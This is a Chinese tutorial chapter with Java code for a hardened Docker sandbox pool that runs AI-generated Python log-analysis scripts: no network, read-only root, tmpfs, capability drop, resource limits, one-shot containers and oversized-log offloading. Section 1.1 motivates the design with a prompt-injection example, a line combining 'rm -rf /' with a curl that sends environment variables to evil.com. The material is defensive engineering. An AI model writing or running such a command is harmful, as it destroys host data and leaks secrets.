# 07C - Docker 零挂载安全沙箱池：8 重内核隔离、内存 TAR 流与大日志分流

> **所属卷**：第三卷 · MySQL 持久化内核、Redis 高阶治理与异步安全底座  
> **阅读难度**：★★★☆☆（把云原生安全隔离与 JUC 预热池深度融入 AI Agent 运行时）  
> **前置阅读**：[07B-RedisZSet精确延迟重试调度器与FullJitter防惊群.md](./07B-RedisZSet精确延迟重试调度器与FullJitter防惊群.md)

---

## 本课源码定位导航表

| 涉及文件（相对仓库根目录） | 核心类 | 关键职责与方法 | 起止行号 |
| :--- | :--- | :--- | :---: |
| `aegis-runtime/src/main/java/com/aegisops/runtime/sandbox/SandboxSpec.java` | 8 重安全隔离规格 | `hardenedDefault()` | L1–L33 |
| `aegis-runtime/src/main/java/com/aegisops/runtime/sandbox/TarArchiveBuilder.java` | 内存 TAR 字节流打包器 | `buildFromTextFiles()`（零宿主机磁盘落盘） | L1–L40 |
| `aegis-runtime/src/main/java/com/aegisops/runtime/sandbox/DockerJavaContainerRuntime.java` | Docker Engine 运行时 | `client()`（`ReentrantLock` 懒加载） / `createAndStartWarmContainer()` / `uploadTarToTmp()` / `execCommand()`（8192B 截断） | L1–L168 |
| `aegis-runtime/src/main/java/com/aegisops/runtime/sandbox/WarmSandboxPool.java` | 预热沙箱池 | `prewarm()` / `executePythonAnalysis()`（用完即毁） / `replenishAsync()` | L1–L165 |
| `aegis-runtime/src/main/java/com/aegisops/runtime/sandbox/SandboxLogOffloader.java` | 主链路大日志自动分流器 | `offloadIfOversized()`（>4000 字符进沙箱聚合或安全截断） | L1–L70 |

---

## 一、零基础通识课：Linux 容器隔离到底靠什么？为什么要“零宿主机挂载”？

### 1.1 为什么运维 Agent 需要安全沙箱？
线上突发雪崩时，微服务 1 分钟就能吐出 **50,000 行报错堆栈**！如果直接把这几万行日志全塞进大模型 Prompt：
1. 瞬间撑爆大模型上下文窗口（Context Window Overflow）直接报错；
2. 哪怕没撑爆，单轮就烧掉几万 Token，成本爆炸！
3. 如果未来让 Agent 生成 Python 脚本去分析日志/算 P99/画统计直方图，绝不能在 Java 宿主机上直接 `Runtime.getRuntime().exec("python3 ...")` 裸跑——万一日志里有 Prompt 注入诱使模型写出 `os.system("rm -rf / && curl evil.com/steal?env=" + os.environ)`，整个生产服务器当场沦陷！

### 1.2 通俗看懂 Docker 8 重内核硬隔离（Linux Namespace + Cgroups + Capabilities）
把每个容器想象成一个**全封闭无窗无门、断水断电的透明防爆玻璃罩**：
1. **`--network=none`（网络命名空间彻底断网）**：玻璃罩里一根网线都不接！恶意代码想连外网反弹 Shell、或者扫公司内网的 MySQL/Redis？门都没有，直接 `Network is unreachable`！
2. **`--read-only`（只读根文件系统）**：容器里的 `/bin`、`/usr`、`/etc` 全部只读，恶意代码连改一个系统文件都报 `Read-only file system`！
3. **`/tmp` 挂载 64MB 内存 `tmpfs (rw,nosuid,size=64m)`**：唯一允许读写的地方是一块 **64MB 纯内存盘**（绝不碰宿主机硬盘，写满 64MB 立刻报错，容器一销毁内存瞬间蒸发，且 `nosuid` 禁止提权）！
4. **`--pids-limit=64`（防 Fork 炸弹）**：最多只能建 64 个子进程，恶意脚本疯狂 `fork()` 也拖不死宿主机内核进程表！
5. **`--memory=256m` & `--cpus=0.5`（Cgroups 硬算力封顶）**：防内存泄漏 OOM 宿主机与死循环抢光 CPU！
6. **`--cap-drop=ALL`（剥夺全部 Linux 内核特权能力）**：连挂载磁盘、抓包、改系统时间等所有特权能力一键清零！
7. **`--user=65534:65534`（强制 `nobody` 非 root 极低权限用户）**；
8. **零宿主机 Bind Mount（绝不用 `-v /host/tmp:/tmp`）**：避免宿主机路径遍历攻击与 Windows WSL2 / Linux 路径权限跨平台灾难！

---

## 二、完整源码逐行精读

### 2.1 硬隔离规格与内存 TAR 打包器：`SandboxSpec.java` & `TarArchiveBuilder.java`

```java
// SandboxSpec.java (L18-L32) —— 把 8 重安全红线固化成不可变 record 默认规格！
public static SandboxSpec hardenedDefault() {
    return new SandboxSpec(
            "python:3.12-alpine",  // 极简 Alpine Python 镜像，启动快、攻击面小
            "none",                // 1. 彻底断网
            true,                  // 2. 根文件系统只读
            "rw,nosuid,size=64m",  // 3. /tmp 64MB 内存 tmpfs（禁 SUID 提权）
            64L,                   // 4. PID 上限 64（防 Fork 炸弹）
            256L * 1024 * 1024,    // 5. 内存硬限 256MB
            500_000_000L,          // 6. CPU 硬限 0.5 核（500,000,000 纳核）
            true,                  // 7. CAP_DROP = ALL
            "65534:65534",         // 8. 非 root nobody 用户
            8192                   // 9. stdout/stderr 各自最大截断 8KB（防输出炸弹打爆 JVM 堆！）
    );
}
```

```java
// TarArchiveBuilder.java (L21-L39) —— 全程在 JVM 字节数组里打包 POSIX TAR，不往宿主机硬盘写 1 个临时文件！
public static byte[] buildFromTextFiles(Map<String, String> files) {
    ByteArrayOutputStream bos = new ByteArrayOutputStream();
    try (TarArchiveOutputStream tarOut = new TarArchiveOutputStream(bos)) {
        tarOut.setLongFileMode(TarArchiveOutputStream.LONGFILE_POSIX); // 支持长文件名
        for (Map.Entry<String, String> entry : files.entrySet()) {
            byte[] content = entry.getValue().getBytes(StandardCharsets.UTF_8);
            TarArchiveEntry tarEntry = new TarArchiveEntry(entry.getKey()); // 如 "analyze.py"、"input.log"
            tarEntry.setSize(content.length);
            tarEntry.setMode(0644);                                         // 只读/普通权限，不给可执行位
            tarOut.putArchiveEntry(tarEntry);
            tarOut.write(content);
            tarOut.closeArchiveEntry();
        }
        tarOut.finish();
    } catch (IOException e) {
        throw new IllegalStateException("Failed to build in-memory TAR archive", e);
    }
    return bos.toByteArray();
}
```
> **真实依赖排坑实录**：我们在引入 `docker-java-core:3.4.2` 和 `commons-compress:1.27.1` 写这个打包器时，单测突然爆出 `NoSuchMethodError: FileTimes.toUnixTime`！用 `mvn dependency:tree` 一查，发现 `docker-java-core` 传递拉进来一个老版本 `commons-io` 覆盖了新版本！在 `aegis-runtime/pom.xml` 中显式锁定 `commons-io:2.18.0` 后当场根治！

---

### 2.2 无 `synchronized` 懒加载与 8KB 流式截断：`DockerJavaContainerRuntime.java`（L33–L158）

```java
@Component
public class DockerJavaContainerRuntime implements ContainerRuntime {

    private final boolean dockerEnabled;
    private final ReentrantLock initLock = new ReentrantLock(); // ① ★ 用 ReentrantLock 替代 synchronized 做 DCL 双重检查！
    private volatile DockerClient dockerClient;                 //    既保证全仓 0 synchronized 防虚拟线程 Pinning，
                                                                //    又保证未开启 Docker 时应用启动零连接报错！
    private DockerClient client() {
        if (!dockerEnabled) {
            throw new IllegalStateException("Docker sandbox is disabled (set aegis.sandbox.docker-enabled=true to enable)");
        }
        if (dockerClient == null) {
            initLock.lock();
            try {
                if (dockerClient == null) {
                    DefaultDockerClientConfig config = DefaultDockerClientConfig.createDefaultConfigBuilder().build();
                    ApacheDockerHttpClient httpClient = new ApacheDockerHttpClient.Builder()
                            .dockerHost(config.getDockerHost())
                            .sslConfig(config.getSSLConfig())
                            .maxConnections(32)
                            .connectionTimeout(Duration.ofSeconds(5))
                            .responseTimeout(Duration.ofSeconds(30))
                            .build();
                    dockerClient = DockerClientImpl.getInstance(config, httpClient);
                }
            } finally {
                initLock.unlock();
            }
        }
        return dockerClient;
    }

    // ② 预热创建一个空容器并让它静默 sleep 300 秒待命（零 CPU 占用！）
    @Override
    public String createAndStartWarmContainer(SandboxSpec spec) {
        HostConfig hostConfig = HostConfig.newHostConfig()
                .withNetworkMode(spec.networkMode())
                .withReadonlyRootfs(spec.readonlyRootfs())
                .withTmpFs(Map.of("/tmp", spec.tmpfsOptions()))
                .withPidsLimit(spec.pidsLimit())
                .withMemory(spec.memoryBytes())
                .withNanoCPUs(spec.nanoCpus());
        if (spec.dropAllCapabilities()) {
            hostConfig.withCapDrop(Capability.ALL);
        }
        CreateContainerResponse created = client().createContainerCmd(spec.image())
                .withHostConfig(hostConfig)
                .withUser(spec.user())
                .withWorkingDir("/tmp")
                .withCmd("sleep", "300")
                .exec();
        client().startContainerCmd(created.getId()).exec();
        return created.getId();
    }

    // ③ ★ 零挂载核心一步：把内存 TAR 字节流通过 Docker putArchive API 直接解压注入容器内存 /tmp！
    @Override
    public void uploadTarToTmp(String containerId, byte[] tarBytes) {
        client().copyArchiveToContainerCmd(containerId)
                .withTarInputStream(new ByteArrayInputStream(tarBytes))
                .withRemotePath("/tmp")
                .exec();
    }

    // ④ ★ 限时执行 + 流式输出 8192 字节硬截断（彻底免疫“死循环 print 日志炸弹”打爆宿主机 JVM OOM！）
    @Override
    public SandboxExecutionResult execCommand(String containerId, String[] cmd, long timeoutMs, int maxOutputBytes) {
        ...
        ResultCallback.Adapter<Frame> callback = new ResultCallback.Adapter<>() {
            @Override
            public void onNext(Frame frame) {
                byte[] payload = frame.getPayload();
                if (payload == null) return;
                ByteArrayOutputStream target = frame.getStreamType() == StreamType.STDERR ? stderr : stdout;
                if (target.size() >= maxOutputBytes) {       // 已达 8192B 上限 -> 直接丢弃并标记 truncated = true！
                    truncated.set(true);
                    return;
                }
                int allowed = Math.min(payload.length, maxOutputBytes - target.size());
                target.write(payload, 0, allowed);
                if (allowed < payload.length) truncated.set(true);
            }
        };
        boolean finished = client().execStartCmd(exec.getId()).exec(callback).awaitCompletion(timeoutMs, TimeUnit.MILLISECONDS);
        ...
    }
}
```

---

### 2.3 “一次性纸杯机”预热池与主链路大日志分流：`WarmSandboxPool.java` & `SandboxLogOffloader.java`

#### ① `WarmSandboxPool.java`（L75–L125）：借用免冷启 → 用完即毁 → 有界异步补池
```java
public SandboxExecutionResult executePythonAnalysis(String pythonScript, String logPayload, long timeoutMs) {
    acquireBulkhead();                             // ① Semaphore(4) 舱壁防并发起容器打爆宿主机
    String containerId = null;
    try {
        Map<String, String> files = new LinkedHashMap<>();
        files.put("analyze.py", pythonScript);
        files.put("input.log", logPayload != null ? logPayload : "");
        byte[] tarBytes = TarArchiveBuilder.buildFromTextFiles(files);

        containerId = warmQueue.poll();            // ② O(1) 从 ArrayBlockingQueue 借用预热空容器（省去冷启动！）
        if (containerId != null) {
            warmHitCount.incrementAndGet();
        } else {
            containerId = runtime.createAndStartWarmContainer(spec); // 池空兜底即时新建
        }

        runtime.uploadTarToTmp(containerId, tarBytes);
        return runtime.execCommand(
                containerId,
                new String[]{"python3", "/tmp/analyze.py", "/tmp/input.log"},
                timeoutMs, spec.maxOutputBytes()
        );
    } finally {
        if (containerId != null) {
            // ③ ★ 铁律：One-Shot Destroy（用完即毁）！绝不把跑过代码的容器放回池子给下一个任务复用！
            runtime.forceRemoveContainer(containerId);
            destroyedCount.incrementAndGet();
            // ④ 后台有界线程池(1~2 线程, DiscardPolicy) 悄悄补一个全新干净容器进 warmQueue！
            replenishAsync();
        }
        sandboxBulkhead.release();
    }
}
```

#### ② `SandboxLogOffloader.java`（L17–L70）：怎么无缝接入 `HybridAgentEngine` 主链路？
在 `HybridAgentEngine.java:229`，初筛日志强制经过 `sandboxLogOffloader.offloadIfOversized(rawLogs)`：
- **长度 ≤ 4000 字符**：零开销原样返回；
- **长度 > 4000 字符 且 `aegis.sandbox.docker-enabled=true`**：自动把完整大日志送入 `WarmSandboxPool` 执行内置 Python `Counter(lines).most_common(10)` 聚合统计，把 5 万行雪崩日志瞬间压缩成 10 行带精确出现次数的摘要回传大模型！
- **未开启 Docker（或沙箱调用异常）**：平滑降级截取前 4000 字符并附带 `...[TRUNCATED_FOR_CONTEXT_PROTECTION originalChars=...]` 显式标记，绝不因没开 Docker 影响主流程！

---

## 三、小白看源码必卡 5 问（FAQ）

1. **Q：为什么预热池要把容器 `sleep 300` 启动好放着，用完又立刻销毁？不是浪费吗？**  
   **A**：一点不浪费！创建容器并启动 `sleep 300` 进程几乎**0% CPU、仅占几 MB 内存**，但它把最慢的几百毫秒“容器创建 + Namespace 初始化 + 启动”从**用户同步等待路径**挪到了**后台异步补池线程**里！而“用完即毁”则是安全底线——哪怕上一个任务有残余临时文件、恶意驻留子进程或内存敏感数据，随着 `forceRemoveContainer` 一瞬间彻底灰飞烟灭！

2. **Q：为什么 `ContainerRuntime` 要抽象成接口，再由 `DockerJavaContainerRuntime` 去实现？**  
   **A**：两大核心收益：① **测试解耦**：`WarmSandboxPoolTest` 可以用内存 Fake 实现在不开 Docker Daemon 的机器上 1 秒验证完预热命中、内存 TAR 解包、8192B 截断、用完即毁和异步补池全部并发逻辑；② **架构演进**：未来从普通 Docker `runc` 升级为更强隔离的 **gVisor / Firecracker microVM / K8s Pod Sandbox**，上层 `WarmSandboxPool` 和 `SandboxLogOffloader` 一行代码都不用改！

3. **Q：如果恶意脚本在容器里死循环 `while True: pass`，`execCommand` 超时返回后容器里的死循环进程还在跑吗？**  
   **A**：不会！因为 `execCommand` 超时返回后，紧接着就进入 `WarmSandboxPool` 的 **`finally` 块执行 `forceRemoveContainer(containerId)`**（等价于 `docker rm -f`），内核会直接向容器内整个 PID Namespace 发送 `SIGKILL` 瞬间秒杀所有死循环进程！

4. **Q：为什么 `SandboxSpec` 里 `/tmp` 要加 `nosuid`？**  
   **A**：`nosuid` 禁止 `/tmp` 目录下的任何二进制文件通过 `setuid` 位提权，配合 `--user=65534:65534` 和 `--cap-drop=ALL` 封死经典容器内提权链路。

5. **Q：控制台或运维想单独测试执行一段 Python 沙箱脚本有独立接口吗？**  
   **A**：有！见 `SandboxController.java`（`POST /api/v1/sandbox/analyze` 和 `GET /api/v1/sandbox/stats`），方便直接观测预热池命中数、销毁数和硬隔离规格。

---

## 四、IDEA 逐行 Debug 作业 + 面试升华

### 动手 Debug 实操
打开 `WarmSandboxPoolTest.java`，在 `WarmSandboxPool.java:85`（`warmQueue.poll()`）和 `TarArchiveBuilder.java:24`（构造内存 TAR）打 2 个断点，Debug 运行全部用例：亲眼见证预热命中计数 `warmHitCount` 递增、内存 TAR 解包出完整的 `analyze.py` 和 `input.log`、以及每次执行完 `destroyedCount` 精准加 1 且后台异步补回满池！

### ⚠️ 当前短板
- 如果宿主机 Java 进程被 `kill -9` 强杀来不及走 `@PreDestroy`，预热队列里的 `sleep 300` 容器最多存活 5 分钟后自动退出（未做启动时按 Label 自动 GC 清理孤儿容器）。

### 📌 生产延伸
- 给所有预热容器统一打上 Docker Label（`aegis.managed=true`），节点启动和定时任务自动扫除残留孤儿容器；高安全多租户生产环境将 `ContainerRuntime` 切换为 **Firecracker microVM** 或 **gVisor** 彻底隔离宿主机 Linux 内核。

### 💬 一句话面试话术
> **“针对大日志撑爆 LLM 上下文与不信任脚本执行风险，我们基于 `docker-java` 落地了 8 重内核硬隔离沙箱（断网、只读根盘、64MB `tmpfs`、`CAP_DROP=ALL`、非 root、PID/CPU/内存硬限 + 8KB 流式输出截断防 OOM），用内存 POSIX TAR 流 `putArchive` 彻底告别宿主机 Bind Mount，并借助 `ArrayBlockingQueue` 预热池实现‘借用免冷启、用完即毁、有界线程池异步补池’，通过 `SandboxLogOffloader` 无缝接入主链路对超 4000 字大日志自动压缩分流。”**
